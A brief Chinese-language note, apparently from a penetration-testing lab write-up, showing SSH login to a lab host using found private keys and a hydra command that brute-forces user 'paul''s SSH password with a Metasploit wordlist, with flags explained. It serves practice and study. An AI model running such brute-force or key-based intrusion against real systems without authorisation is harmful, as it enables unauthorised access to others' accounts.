## ssh

首先使用chmod修改key文件的权限，然后指定key文件

```
beatjean@kka:~/Desktop/home/paul/keys$ chmod 600 id_key*
beatjean@kka:~/Desktop/home/paul/keys$ ssh -l paul 192.168.56.101 -i id_key4
```

## 使用hydra爆破ssh

`hydra -l paul -w 5 -P /usr/share/wordlists/metasploit/password.lst -f 192.168.56.101 ssh`

- -l指定用户名
- -w 5  指定每个线程回应时间为5秒
- -P 指定密码字典文件
- -f 成功爆破第一个密码即停止